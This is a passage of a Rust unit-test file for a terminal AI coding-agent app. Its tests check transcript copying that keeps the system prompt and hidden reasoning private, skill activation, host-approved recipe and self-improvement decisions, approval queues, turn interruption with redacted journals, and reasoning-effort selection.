    assert!(values.contains(&"provider-visible"));
    assert!(!values.iter().any(|value| value.contains("must-not-copy")));
}

#[test]
fn copy_all_uses_privacy_safe_visible_projection_and_reports_failures() {
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.show_thinking = false;
    state.messages = vec![
        Message {
            retrieved_spans: Some(Vec::new()),
            role: Role::System,
            content: "SYSTEM PROMPT MUST STAY PRIVATE".into(),
            tool_calls: None,
            thinking: None,
            timestamp: chrono::Utc::now(),
            response_items: Vec::new(),
        },
        Message {
            retrieved_spans: Some(Vec::new()),
            role: Role::User,
            content: "Visible request 🙂".into(),
            tool_calls: None,
            thinking: None,
            timestamp: chrono::Utc::now(),
            response_items: Vec::new(),
        },
        Message {
            retrieved_spans: Some(Vec::new()),
            role: Role::Assistant,
            content: "Visible **Markdown** answer".into(),
            tool_calls: Some(vec![ToolCall {
                observation: None,
                output_source: None,
                arguments_retrieved_spans: Vec::new(),
                id: "diff-call".into(),
                name: "apply_patch".into(),
                arguments: r#"{"patch":"*** Begin Patch\n+safe\n*** End Patch"}"#.into(),
                status: ToolStatus::Done,
                output: Some("@@ file @@\n-old\n+new".into()),
                started_at: None,
            }]),
            thinking: Some("HIDDEN REASONING MUST STAY PRIVATE".into()),
            timestamp: chrono::Utc::now(),
            response_items: Vec::new(),
        },
    ];
    state.streaming = Some(StreamingState {
        provider_text: Default::default(),
        content: "Active streaming tail 界".into(),
        tool_calls: Vec::new(),
        thinking: Some("HIDDEN STREAM REASONING".into()),
        response_items: Vec::new(),
        last_usage: None,
        usage_handle: crate::usage::UsageHandle::test_handle(),
        reasoning_started_at: None,
        reasoning_duration: None,
        generation_started_at: None,
    });
    let copied = std::cell::RefCell::new(String::new());
    assert!(copy_all_transcript_with(&mut state, |text| {
        *copied.borrow_mut() = text.to_string();
        Ok(())
    }));
    let copied = copied.borrow();
    assert!(copied.contains("Visible request 🙂"));
    assert!(copied.contains("Visible Markdown answer"));
    assert!(copied.contains("@@ file @@"));
    assert!(copied.contains("Active streaming tail 界"));
    assert!(!copied.contains("SYSTEM PROMPT"));
    assert!(!copied.contains("HIDDEN REASONING"));
    assert!(!copied.contains("HIDDEN STREAM"));
    assert!(!copied.contains('▌'));
    drop(copied);

    assert!(!copy_all_transcript_with(&mut state, |_| Err(())));
    assert_eq!(
        state.status_message.as_deref(),
        Some("Clipboard unavailable; nothing was copied")
    );
}

#[test]
fn copy_all_waits_for_complete_paged_history() {
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.messages.push(Message {
        retrieved_spans: Some(Vec::new()),
        role: Role::Assistant,
        content: "recent tail".into(),
        tool_calls: None,
        thinking: None,
        timestamp: chrono::Utc::now(),
        response_items: Vec::new(),
    });
    state.session_history = Some(crate::app::SessionHistoryState {
        storage_key: "saved".into(),
        session_id: uuid::Uuid::nil(),
        storage_generation: uuid::Uuid::nil(),
        start_index: 99,
        total_messages: 100,
        busy: false,
        request_older: false,
        request_full: false,
        resume_submit: false,
        generation: 1,
        error: None,
    });

    request_copy_all_transcript(&mut state);
    assert!(state.copy_all_after_history);
    assert!(state.session_history.as_ref().unwrap().request_full);
    assert!(state.status_message.as_deref().unwrap().contains("1/100"));
}

#[test]
fn learned_recipe_decisions_are_host_owned_and_digest_bound() {
    let review = crate::app::LearnedRecipeReview {
        server: "codex-team".into(),
        recipe_id: "cargo-check".into(),
        digest: "a".repeat(64),
        repository_revision: "b".repeat(64),
        markdown: "review".into(),
    };
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.learned_recipe_review = Some(review.clone());
    let resolution = crate::interaction::InteractionResolution {
        id: crate::interaction::InteractionId::new(),
        tool_call_id: None,
        outcome: crate::interaction::InteractionOutcome::Answer(
            crate::interaction::InteractionAnswer {
                selected: vec!["approve".into()],
                text: None,
            },
        ),
    };

    assert!(resolve_learned_recipe_decision(&mut state, &resolution));
    assert_eq!(
        state.learned_recipe_request,
        Some(crate::app::LearnedRecipeRequest::Decide {
            server: review.server.clone(),
            recipe_id: review.recipe_id.clone(),
            digest: review.digest.clone(),
            repository_revision: review.repository_revision.clone(),
            decision: crate::app::LearnedRecipeDecision::ApproveGlobal,
        })
    );
    assert!(state.learned_recipe_review.is_none());

    state.learned_recipe_request = None;
    state.learned_recipe_review = Some(review);
    let later = crate::interaction::InteractionResolution {
        id: crate::interaction::InteractionId::new(),
        tool_call_id: None,
        outcome: crate::interaction::InteractionOutcome::Answer(
            crate::interaction::InteractionAnswer {
                selected: vec!["later".into()],
                text: None,
            },
        ),
    };
    assert!(resolve_learned_recipe_decision(&mut state, &later));
    assert!(state.learned_recipe_request.is_none());
    assert_eq!(
        state.status_message.as_deref(),
        Some("Learned recipe left unapproved")
    );
}

#[test]
fn learned_recipe_preview_renders_exact_typed_commands() {
    let preview = serde_json::json!({
        "proposal": {
            "recipe_id": "cargo-check",
            "summary": "Observed evidence chain",
            "digest": "a".repeat(64),
            "source_evidence_ids": ["ev-1"],
            "definition": {
                "commands": [{
                    "program": "cargo",
                    "args": ["test", "name with space", "--no-fail-fast"],
                    "working_directory": "."
                }],
                "applicability": {"ecosystem": "rust"},
                "limits": {"total_seconds": 1200},
                "safety_classification": "evidence_only"
            }
        },
        "global_scope_warning": "Global approval activates exact matches.",
        "isolation": {"ready": true},
        "known_risks": ["Manifest drift disables activation"]
    });

    let rendered = render_learned_recipe_preview(&preview);
    assert!(rendered.contains(
            r#"{"args":["test","name with space","--no-fail-fast"],"program":"cargo","working_directory":"."}"#
        ));
    assert!(rendered.contains("no-fail-fast"));
}

#[test]
fn self_improvement_controls_are_host_owned_and_revision_bound() {
    let review = crate::app::SelfImproveReview {
        server: "codex-team".into(),
        revision: "c".repeat(64),
        paused: false,
        markdown: "review".into(),
    };
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.self_improve_review = Some(review.clone());
    let resolution = crate::interaction::InteractionResolution {
        id: crate::interaction::InteractionId::new(),
        tool_call_id: None,
        outcome: crate::interaction::InteractionOutcome::Answer(
            crate::interaction::InteractionAnswer {
                selected: vec!["rollback-ca".into()],
                text: None,
            },
        ),
    };

    assert!(resolve_self_improve_decision(&mut state, &resolution));
    assert_eq!(
        state.self_improve_request,
        Some(crate::app::SelfImproveRequest::Decide {
            server: review.server,
            revision: review.revision,
            decision: crate::app::SelfImproveDecision::RollbackCa,
        })
    );
    assert!(state.self_improve_review.is_none());
}

#[test]
fn self_improvement_status_renders_core_overlays_usage_slots_and_timeline() {
    let rendered = render_self_improve_status(
        &serde_json::json!({
            "enrolled": true,
            "paused": false,
            "revision": "a".repeat(64),
            "active_objective_id": "objective-1",
            "shared_core_revision": "core-7",
            "trace_count": 12,
            "usage": {
                "experiments": 4,
                "promotions": 2,
                "rollbacks": 1,
                "input_tokens": 100,
                "output_tokens": 20,
                "estimated_microusd": 125000
            },
            "vault": {"free_bytes": 20_u64 * 1024 * 1024 * 1024},
            "provider_overlay_revisions": {"mimo/model": "overlay-2"},
            "components": {"ca": {"active": "b", "previous": "a"}}
        }),
        &serde_json::json!({"objectives": [{"objective_id": "objective-1", "state": "evaluating"}]}),
        &serde_json::json!({"evaluations": [{"receipt_id": "eval-1", "promoted": true}]}),
        &serde_json::json!({"deployments": [{"deployment_id": "deploy-1", "disposition": "activated"}]}),
    );
    for expected in [
        "core-7",
        "mimo/model",
        "overlay-2",
        "objective-1",
        "eval-1",
        "deploy-1",
        "active `b`",
        "$0.1250",
    ] {
        assert!(
            rendered.contains(expected),
            "missing {expected}: {rendered}"
        );
    }
}

#[test]
fn skills_command_activates_views_searches_and_deactivates_exact_ids() {
    let temp = tempfile::tempdir().unwrap();
    let skill_dir = temp.path().join("deploy");
    std::fs::create_dir_all(&skill_dir).unwrap();
    std::fs::write(
        skill_dir.join("SKILL.md"),
        "---\nname: deploy\ndescription: Deploy carefully\naliases: [ship]\n---\nDEPLOY-BODY",
    )
    .unwrap();
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.skills = std::sync::Arc::new(std::sync::Mutex::new(skills::SkillRegistry::discover(
        skills::SkillRoots {
            project: Some(temp.path().to_path_buf()),
            project_boundary: Some(temp.path().to_path_buf()),
            user: None,
            compatibility: Vec::new(),
        },
        &[],
    )));

    manage_skills_command(&mut state, "ship");
    assert!(state.pager_content.contains("deploy"));
    manage_skills_command(&mut state, "activate deploy");
    assert!(state.skills.lock().unwrap().is_active("deploy"));
    manage_skills_command(&mut state, "view deploy");
    assert!(state.pager_content.contains("DEPLOY-BODY"));
    manage_skills_command(&mut state, "deactivate deploy");
    assert!(!state.skills.lock().unwrap().is_active("deploy"));
}

#[test]
fn skills_command_ranks_explained_suggestions_without_activating_them() {
    let temp = tempfile::tempdir().unwrap();
    for (directory, name, description) in [
        (
            "release",
            "release-manager",
            "Coordinate safe production deployment and rollback",
        ),
        (
            "review",
            "rust-review",
            "Review Rust code for correctness and maintainability",
        ),
    ] {
        let skill_dir = temp.path().join(directory);
        std::fs::create_dir_all(&skill_dir).unwrap();
        std::fs::write(
                skill_dir.join("SKILL.md"),
                format!(
                    "---\nname: {name}\ndescription: {description}\naliases: [{name}-alias]\n---\nPRIVATE-{name}-BODY"
                ),
            )
            .unwrap();
    }
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.skills = std::sync::Arc::new(std::sync::Mutex::new(skills::SkillRegistry::discover(
        skills::SkillRoots {
            project: Some(temp.path().to_path_buf()),
            project_boundary: Some(temp.path().to_path_buf()),
            user: None,
            compatibility: Vec::new(),
        },
        &[],
    )));

    manage_skills_command(
        &mut state,
        "release-manager-alias rust correctness maintainability",
    );
    assert!(state.pager_content.starts_with("Skill suggestions for"));
    assert!(state
        .pager_content
        .contains("Suggestions do not activate skills · activate an exact canonical ID"));
    let release = state.pager_content.find("1. release-manager").unwrap();
    let review = state.pager_content.find("2. rust-review").unwrap();
    assert!(release < review);
    assert!(state
        .pager_content
        .contains("exact alias: release-manager-alias"));
    assert!(state.pager_content.contains("related"));
    assert!(!state.pager_content.contains("PRIVATE-"));
    assert!(state.skills.lock().unwrap().active_refs().is_empty());

    manage_skills_command(&mut state, "activate release-manager-alias");
    assert!(state
        .status_message
        .as_deref()
        .is_some_and(|message| message.contains("unknown skill ID")));
    assert!(state.skills.lock().unwrap().active_refs().is_empty());

    manage_skills_command(&mut state, "no-unrelated-metadata-token");
    assert!(state
        .pager_content
        .contains("No relevant skill suggestions"));
}

#[test]
fn saving_session_persists_only_hash_bound_active_skill_references() {
    let temp = tempfile::tempdir().unwrap();
    let skill_dir = temp.path().join("skills/deploy");
    std::fs::create_dir_all(&skill_dir).unwrap();
    std::fs::write(
        skill_dir.join("SKILL.md"),
        "---\nname: deploy\ndescription: Deploy\n---\nSECRET-BODY-NOT-SERIALIZED",
    )
    .unwrap();
    let mut registry = skills::SkillRegistry::discover(
        skills::SkillRoots {
            project: Some(temp.path().join("skills")),
            project_boundary: Some(temp.path().to_path_buf()),
            user: None,
            compatibility: Vec::new(),
        },
        &[],
    );
    registry.activate_exact("deploy").unwrap();
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.workspace = workspace::WorkspaceContext::discover(temp.path()).unwrap();
    state.cwd = state.workspace.cwd().to_string_lossy().into_owned();
    state.skills = std::sync::Arc::new(std::sync::Mutex::new(registry));
    let store = session::SessionStore::new(temp.path().join("sessions"));

    let id = save_current_session(&mut state, &store).unwrap();
    let restored = store.load(&id.to_string()).unwrap();
    assert_eq!(restored.active_skills.len(), 1);
    let json =
        std::fs::read_to_string(temp.path().join("sessions").join(format!("{id}.json"))).unwrap();
    assert!(!json.contains("SECRET-BODY-NOT-SERIALIZED"));
    assert!(json.contains("sha256"));
}

#[test]
fn approval_and_interaction_modes_block_queue_composer_shortcuts() {
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.interaction = Some(crate::interaction::InteractionState::host(
        crate::interaction::InteractionRequest::from_legacy_question("Choose".into()).unwrap(),
    ));
    assert!(!queue_composer_available(&state));
    state.interaction = None;
    state.approval_queue.begin_batch(vec![PendingApproval {
        tool_name: "run_command".into(),
        tool_args: "{}".into(),
        tool_id: "call-1".into(),
        network_requested: false,
        email_preview: None,
        email_draft_ref: None,
    }]);
    assert!(!queue_composer_available(&state));
}

#[test]
fn approval_queue_update_current_args_replaces_tool_args() {
    let mut queue = app::ApprovalQueue::new();
    queue.begin_batch(vec![app::PendingApproval {
        tool_name: "read_file".into(),
        tool_args: r#"{"path":"/tmp/a.txt"}"#.into(),
        tool_id: "call-1".into(),
        network_requested: false,
        email_preview: None,
        email_draft_ref: None,
    }]);
    assert_eq!(
        queue.current().unwrap().tool_args,
        r#"{"path":"/tmp/a.txt"}"#
    );
    queue.update_current_args(r#"{"path":"/tmp/b.txt"}"#);
    assert_eq!(
        queue.current().unwrap().tool_args,
        r#"{"path":"/tmp/b.txt"}"#
    );
    assert_eq!(queue.current().unwrap().tool_name, "read_file");
    assert_eq!(queue.current().unwrap().tool_id, "call-1");
}

#[test]
fn custom_mode_config_parses_tool_list() {
    let toml = r#"
[agent]
[agent.modes.reviewer]
description = "Code review mode"
tools = ["read_file", "search_files", "list_dir"]
"#;
    let config: CaConfig = toml::from_str(toml).unwrap();
    let mode = config.agent.modes.get("reviewer").unwrap();
    assert_eq!(mode.description, "Code review mode");
    assert_eq!(mode.tools, ["read_file", "search_files", "list_dir"]);
}

#[test]
fn explicit_queue_transition_does_not_interrupt_turn() {
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.turn_lifecycle.begin();
    state.input = "follow up after this".into();
    state.input_cursor = state.input.len();

    assert!(queue_composer_draft(&mut state));
    assert!(state.input.is_empty());
    assert_eq!(state.input_queue.len(), 1);
    assert_eq!(
        state.input_queue.selected().unwrap().text,
        "follow up after this"
    );
    assert_eq!(
        state.turn_lifecycle.outcome,
        activity::TurnOutcome::InProgress
    );

    let definition = crate::workflow::WorkflowDefinition {
        version: 1,
        id: "queue-pause".into(),
        title: "Queue pause".into(),
        steps: vec![crate::workflow::WorkflowStep {
            id: "active".into(),
            depends_on: Vec::new(),
            prompt: "active".into(),
            model: None,
            tools: Some(Vec::new()),
            grants: Vec::new(),
            retry: crate::workflow::WorkflowRetryPolicy::default(),
            output: None,
            evidence: vec![crate::workflow::WorkflowEvidenceGate::AssistantOutput],
            when: None,
            command: None,
            requires_transcript_of: None,
        }],
    }
    .validate()
    .unwrap();
    let loaded = crate::workflow::LoadedWorkflow {
        pause_before_run: false,
        agent_budget: 1024,
        definition,
        relative_path: "workflow.toml".into(),
        digest: "queue".into(),
    };
    let mut workflow = crate::workflow::WorkflowRun::start(
        &loaded,
        "local".into(),
        "model".into(),
        chrono::Utc::now(),
    );
    workflow
        .begin_step(
            &loaded.definition,
            "active",
            "local".into(),
            "model".into(),
            chrono::Utc::now(),
        )
        .unwrap();
    state.workflow_run = Some(workflow);
    state.workflow_execution = Some(crate::workflow::WorkflowExecutionContext {
        step_id: "active".into(),
        provider: "local".into(),
        model: "model".into(),
        tools: Some(std::collections::HashSet::new()),
        grants: Vec::new(),
    });
    state.input = "pause after this".into();
    state.input_cursor = state.input.len();
    assert!(queue_composer_draft(&mut state));
    assert_eq!(
        state.workflow_run.as_ref().unwrap().status,
        crate::workflow::WorkflowRunStatus::Paused
    );
    assert!(state.workflow_pause_requested);
    assert!(state.workflow_execution.is_some());
}

#[tokio::test]
async fn interrupt_turn_invalidates_events_and_holds_drafts_in_every_phase() {
    for phase in [
        activity::ActivityPhase::Sending,
        activity::ActivityPhase::Waiting,
        activity::ActivityPhase::Reasoning,
        activity::ActivityPhase::Responding,
        activity::ActivityPhase::Tool,
        activity::ActivityPhase::Interaction,
        activity::ActivityPhase::Paused,
    ] {
        let mut state = AppState::new(context::ShellHistory::in_memory());
        state.turn_lifecycle.begin();
        state.turn_lifecycle.set_phase(phase);
        state.stream_generation = 42;
        state.input = "keep this replacement draft".into();
        state.input_cursor = 4;
        let queued = state.input_queue.enqueue("do this later").unwrap();
        state.goal_evaluating = true;
        state.goal_resume_requested = true;
        state.goal_continuation_prompt = Some("old goal continuation".into());
        state.workflow_next_requested = true;
        state.soft_pause.request(true);
        let mut stream = Some(tokio::spawn(std::future::pending::<()>()));
        let mut tools = Some(tokio::spawn(std::future::pending::<()>()));
        let mut approval = Some(tokio::spawn(std::future::pending::<()>()));
        let mut goal = Some(tokio::spawn(std::future::pending::<()>()));
        let probes =
            [&stream, &tools, &approval, &goal].map(|task| task.as_ref().unwrap().abort_handle());

        interrupt_active_turn(
            &mut state,
            TurnTaskHandles {
                stream: &mut stream,
                tools: &mut tools,
                approval: &mut approval,
                goal: &mut goal,
            },
        );
        tokio::task::yield_now().await;
        assert!(probes.iter().all(tokio::task::AbortHandle::is_finished));
        assert_eq!(
            state.stream_generation, 43,
            "late generation 42 must be rejected"
        );
        assert_eq!(
            state.turn_lifecycle.outcome,
            activity::TurnOutcome::Cancelled
        );
        assert!(!queue::should_drain_after(state.turn_lifecycle.outcome));
        assert_eq!(state.input, "keep this replacement draft");
        assert_eq!(state.input_cursor, 4);
        assert_eq!(state.input_queue.front().unwrap().id, queued);
        assert!(state.restored_queue_ids.contains(&queued));
        assert!(!state.goal_evaluating);
        assert!(!state.goal_resume_requested);
        assert!(state.goal_continuation_prompt.is_none());
        assert!(!state.workflow_next_requested);
        assert_eq!(state.soft_pause, activity::SoftPauseState::Inactive);
    }
}

#[test]
fn interrupt_marks_started_tools_cancelled() {
    let temp = tempfile::tempdir().unwrap();
    let store = session::SessionStore::new(temp.path());
    let session = session::SessionV2::new("Interrupt", "/workspace", "p", "m", Vec::new());
    let session_id = session.id;
    let secret = r#"{"command":"echo","token":"sk-live-SHOULD-NOT-PERSIST"}"#;
    turn_journal::begin(
        store.access_coordinator().scope(),
        session_id,
        "0:interrupt",
    )
    .unwrap();
    turn_journal::before_tool(
        Some(&session_id.to_string()),
        "cmd-1",
        "run_command",
        secret,
        turn_journal::ApprovalDecision::UserApproved,
    )
    .unwrap();
    let mut state = AppState::new(context::ShellHistory::in_memory());
    state.turn_lifecycle.begin();
    state.current_session = Some(session);
    state.session_store = Some(store.clone());
    let mut stream = None;
    let mut tools = None;
    let mut approval = None;
    let mut goal = None;
    interrupt_active_turn(
        &mut state,
        TurnTaskHandles {
            stream: &mut stream,
            tools: &mut tools,
            approval: &mut approval,
            goal: &mut goal,
        },
    );
    let journal = store
        .access_coordinator()
        .scope()
        .join("turn-journal")
        .join(format!("{session_id}.json"));
    let text = std::fs::read_to_string(&journal).unwrap();
    assert!(text.contains("\"phase\":\"cancelled\""));
    assert!(text.contains("cmd-1"));
    assert!(text.contains(&turn_journal::arguments_digest(secret)));
    assert!(!text.contains("sk-live-SHOULD-NOT-PERSIST"));
    assert!(!text.contains("echo"));
    assert!(!state.approval_queue.is_active());
    turn_journal::close(session_id).unwrap();
}

#[test]
fn interrupt_pairs_unfinished_calls_and_rejects_late_approval() {
    let temp = tempfile::tempdir().unwrap();
    let store = session::SessionStore::new(temp.path());
    let session = session::SessionV2::new("Interrupt", "/workspace", "p", "m", Vec::new());
    let session_id = session.id;
    let secret = r#"{"command":"echo","token":"sk-live-SHOULD-NOT-PERSIST"}"#;
    turn_journal::begin(
        store.access_coordinator().scope(),
        session_id,
        "0:interrupt",
    )
    .unwrap();
    turn_journal::before_tool(
        Some(&session_id.to_string()),
        "done-1",
        "read_file",
        r#"{"path":"kept.txt"}"#,
        turn_journal::ApprovalDecision::ModeAllowed,
    )
    .unwrap();
    turn_journal::after_tool(Some(&session_id.to_string()), "done-1", None).unwrap();
    let mut state = AppState::new(context::ShellHistory::in_memory());
    state.turn_lifecycle.begin();
    state.active_turn_start_message_count = Some(0);
    state.current_session = Some(session);
    state.session_store = Some(store.clone());
    state.messages.push(Message {
        retrieved_spans: Some(Vec::new()),
        role: Role::Assistant,
        content: "Working.".into(),
        tool_calls: Some(vec![
            ToolCall {
                observation: None,
                output_source: None,
                arguments_retrieved_spans: Vec::new(),
                id: "done-1".into(),
                name: "read_file".into(),
                arguments: r#"{"path":"kept.txt"}"#.into(),
                status: ToolStatus::Done,
                output: Some("kept".into()),
                started_at: None,
            },
            ToolCall {
                observation: None,
                output_source: None,
                arguments_retrieved_spans: Vec::new(),
                id: "pending-1".into(),
                name: "run_command".into(),
                arguments: secret.into(),
                status: ToolStatus::Running,
                output: None,
                started_at: Some(chrono::Utc::now()),
            },
        ]),
        thinking: None,
        timestamp: chrono::Utc::now(),
        response_items: Vec::new(),
    });
    state.approval_queue.begin_batch(vec![PendingApproval {
        tool_name: "run_command".into(),
        tool_args: secret.into(),
        tool_id: "pending-1".into(),
        network_requested: false,
        email_preview: None,
        email_draft_ref: None,
    }]);
    let mut stream = None;
    let mut tools = None;
    let mut approval = None;
    let mut goal = None;
    interrupt_active_turn(
        &mut state,
        TurnTaskHandles {
            stream: &mut stream,
            tools: &mut tools,
            approval: &mut approval,
            goal: &mut goal,
        },
    );
    let calls = state.messages[0]
        .tool_calls
        .as_ref()
        .expect("interrupted batch stays paired");
    assert_eq!(calls[0].output.as_deref(), Some("kept"));
    assert_eq!(calls[1].output.as_deref(), Some("Cancelled"));
    assert_eq!(calls[1].status, ToolStatus::Error);
    let journal = store
        .access_coordinator()
        .scope()
        .join("turn-journal")
        .join(format!("{session_id}.json"));
    let text = std::fs::read_to_string(&journal).unwrap();
    assert!(text.contains("\"phase\":\"finished\""));
    assert!(text.contains("\"phase\":\"cancelled\""));
    assert!(text.contains("pending-1"));
    assert!(!text.contains("sk-live-SHOULD-NOT-PERSIST"));
    assert!(turn_journal::approval_is_fenced(
        Some(&session_id.to_string()),
        "pending-1"
    ));
    assert!(matches!(
        turn_journal::before_tool(
            Some(&session_id.to_string()),
            "pending-1",
            "run_command",
            secret,
            turn_journal::ApprovalDecision::UserApproved,
        )
        .unwrap(),
        turn_journal::ToolGate::Hold { .. }
    ));
    assert!(!state.approval_queue.is_active());
    turn_journal::close(session_id).unwrap();
}

#[test]
fn global_interrupt_key_stops_with_overlays_and_approval() {
    use crossterm::event::{KeyCode, KeyModifiers};
    let mut state = AppState::new(context::ShellHistory::in_memory());
    state.turn_lifecycle.begin();
    state.model_picker_open = true;
    assert!(is_turn_stop_event(
        &state,
        &tui::Event::Key(KeyCode::Char('c'), KeyModifiers::CONTROL)
    ));
    assert!(!is_turn_stop_event(
        &state,
        &tui::Event::Key(KeyCode::Esc, KeyModifiers::NONE)
    ));
    state.model_picker_open = false;
    state.approval_queue.begin_batch(vec![PendingApproval {
        tool_name: "run_command".into(),
        tool_args: "{}".into(),
        tool_id: "old".into(),
        network_requested: false,
        email_preview: None,
        email_draft_ref: None,
    }]);
    assert!(is_turn_stop_event(
        &state,
        &tui::Event::Key(KeyCode::Esc, KeyModifiers::NONE)
    ));
    let mut stream = None;
    let mut tools = None;
    let mut approval = None;
    let mut goal = None;
    interrupt_active_turn(
        &mut state,
        TurnTaskHandles {
            stream: &mut stream,
            tools: &mut tools,
            approval: &mut approval,
            goal: &mut goal,
        },
    );
    assert!(!state.approval_queue.is_active());
    assert!(!state.manual_resolutions.is_active());
    assert!(state.interaction.is_none());
    assert!(!is_turn_stop_event(
        &state,
        &tui::Event::Key(KeyCode::Char('c'), KeyModifiers::CONTROL)
    ));
}

#[test]
fn interrupt_submission_removes_only_selected_queue_item_and_preserves_images() {
    let temp = tempfile::tempdir().unwrap();
    let store = session::SessionStore::new(temp.path());
    let mut state = AppState::new(context::ShellHistory::in_memory());
    state.turn_lifecycle.begin();
    let selected = state.input_queue.enqueue("old draft").unwrap();
    let held = state.input_queue.enqueue("other draft").unwrap();
    state.pasted_images.push(
        crate::image_content::RawClipboardImage::new(1, 1, vec![0, 0, 0, 255])
            .unwrap()
            .normalize()
            .unwrap(),
    );
    let mut stream = None;
    let mut tools = None;
    let mut approval = None;
    let mut goal = None;
    assert_eq!(
        prepare_interrupt_submission(
            &mut state,
            "replacement",
            Some(selected),
            &store,
            TurnTaskHandles {
                stream: &mut stream,
                tools: &mut tools,
                approval: &mut approval,
                goal: &mut goal
            }
        ),
        Some("replacement".into())
    );
    assert_eq!(state.input_queue.len(), 1);
    assert_eq!(state.input_queue.front().unwrap().id, held);
    assert!(state.restored_queue_ids.contains(&held));
    assert_eq!(state.pasted_images.len(), 1);
    assert_eq!(state.input_history.last().unwrap(), "replacement");
    assert_eq!(
        state.turn_lifecycle.outcome,
        activity::TurnOutcome::Cancelled
    );
}

#[test]
fn interrupt_submission_save_failure_keeps_replacement_and_stops_old_turn() {
    let temp = tempfile::tempdir().unwrap();
    let bad_root = temp.path().join("not-a-directory");
    std::fs::write(&bad_root, "fixture").unwrap();
    let store = session::SessionStore::new(&bad_root);
    let mut state = AppState::new(context::ShellHistory::in_memory());
    state.turn_lifecycle.begin();
    state.stream_generation = 9;
    let mut stream = None;
    let mut tools = None;
    let mut approval = None;
    let mut goal = None;
    assert!(prepare_interrupt_submission(
        &mut state,
        "keep this correction",
        None,
        &store,
        TurnTaskHandles {
            stream: &mut stream,
            tools: &mut tools,
            approval: &mut approval,
            goal: &mut goal
        },
    )
    .is_none());
    assert_eq!(state.input, "keep this correction");
    assert_eq!(state.input_cursor, state.input.len());
    assert_eq!(state.stream_generation, 10);
    assert!(!state.turn_lifecycle.is_active());
    assert!(state
        .status_message
        .as_deref()
        .unwrap()
        .contains("draft kept"));
}

#[test]
fn image_bearing_busy_draft_is_not_queued_or_lost() {
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.turn_lifecycle.begin();
    state.input = "keep this image with this draft".into();
    state.input_cursor = state.input.len();
    state.pasted_images.push(
        crate::image_content::RawClipboardImage::new(1, 1, vec![0, 0, 0, 255])
            .unwrap()
            .normalize()
            .unwrap(),
    );

    assert!(!queue_composer_draft(&mut state));
    assert_eq!(state.input, "keep this image with this draft");
    assert_eq!(state.pasted_images.len(), 1);
    assert!(state.input_queue.is_empty());
    assert_eq!(
        state.status_message.as_deref(),
        Some("Remove pasted images before queueing this draft")
    );
}

#[test]
fn queued_large_paste_persists_the_payload_not_its_placeholder() {
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.turn_lifecycle.begin();
    let payload = "long payload ".repeat(100);
    let marker = tui::composer::large_paste_placeholder(payload.chars().count());
    state.input = format!("review {marker}");
    state.input_cursor = state.input.len();
    let start = "review ".len();
    state
        .composer_ui
        .register_large_paste(start..state.input.len(), payload.clone());

    assert!(queue_composer_draft(&mut state));
    let expected = format!("review {payload}");
    assert_eq!(
        state.input_queue.front().map(|input| input.text.as_str()),
        Some(expected.as_str())
    );
}

#[test]
fn reasoning_command_opens_configured_picker_and_keeps_direct_selection() {
    let efforts = vec![
        config::ReasoningEffort::None,
        config::ReasoningEffort::Low,
        config::ReasoningEffort::Medium,
        config::ReasoningEffort::High,
        config::ReasoningEffort::XHigh,
        config::ReasoningEffort::Max,
    ];
    let mut config = CaConfig::default();
    config.model_profiles.insert(
        "local/coder".into(),
        config::ModelProfile {
            reasoning_efforts: efforts.clone(),
            default_reasoning_effort: Some(config::ReasoningEffort::High),
            ..config::ModelProfile::default()
        },
    );
    let model = ModelInfo {
        id: "coder".into(),
        provider: "local".into(),
        display_name: "Coder".into(),
    };
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.current_model = Some(model.clone());
    state.reasoning_effort = Some(config::ReasoningEffort::Medium);

    set_reasoning_command(&mut state, &config, "");

    assert_eq!(
        state.reasoning_picker,
        Some(crate::app::ReasoningPickerState {
            efforts: efforts.clone(),
            selected_idx: 2,
        })
    );
    assert_eq!(
        state.reasoning_effort,
        Some(config::ReasoningEffort::Medium)
    );

    state.reasoning_picker = None;
    state.reasoning_effort = None;
    set_reasoning_command(&mut state, &config, "");
    assert_eq!(state.reasoning_picker.as_ref().unwrap().selected_idx, 3);

    state.reasoning_picker = None;
    set_reasoning_command(&mut state, &config, "xhigh");
    assert!(state.reasoning_picker.is_none());
    assert_eq!(state.reasoning_effort, Some(config::ReasoningEffort::XHigh));
    assert_eq!(state.status_message.as_deref(), Some("Reasoning: xhigh"));
}

#[test]
fn astra_reasoning_selection_has_default_and_supported_picker() {
    let mut config = CaConfig::default();
    config.providers.insert(
        "openai-codex".into(),
        crate::provider_connect::FirstClassProvider::OpenAiCodex.candidate(String::new(), None),
    );
    let model = ModelInfo {
        id: "gpt-6-astra".into(),
        provider: "openai-codex".into(),
        display_name: "gpt-6-astra".into(),
    };
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.current_model = Some(model.clone());
    apply_model_reasoning_default(&mut state, &config, &model);
    assert_eq!(
        state.status_message.as_deref(),
        Some("Model: gpt-6-astra · reasoning medium")
    );
    for (width, height) in [(100, 30), (60, 24)] {
        let screen = crate::tui::test_support::render_to_text(&state, width, height);
        assert!(
            screen.contains("Model: gpt-6-astra · reasoning medium"),
            "{screen}"
        );
    }
    set_reasoning_command(&mut state, &config, "");
    assert_eq!(
        state.reasoning_picker.as_ref().unwrap().efforts,
        vec![
            config::ReasoningEffort::Low,
            config::ReasoningEffort::Medium,
            config::ReasoningEffort::High,
            config::ReasoningEffort::XHigh,
            config::ReasoningEffort::Max,
        ]
    );
    state.reasoning_picker = None;
    set_reasoning_command(&mut state, &config, "max");
    assert_eq!(state.reasoning_effort, Some(config::ReasoningEffort::Max));
}

#[test]
fn reasoning_command_does_not_open_picker_when_unavailable() {
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    let config = CaConfig::default();
    set_reasoning_command(&mut state, &config, "");
    assert!(state.reasoning_picker.is_none());
    assert_eq!(
        state.status_message.as_deref(),
        Some("Reasoning unavailable: no model selected")
    );

    state.current_model = Some(ModelInfo {
        id: "coder".into(),
        provider: "local".into(),
        display_name: "Coder".into(),
    });
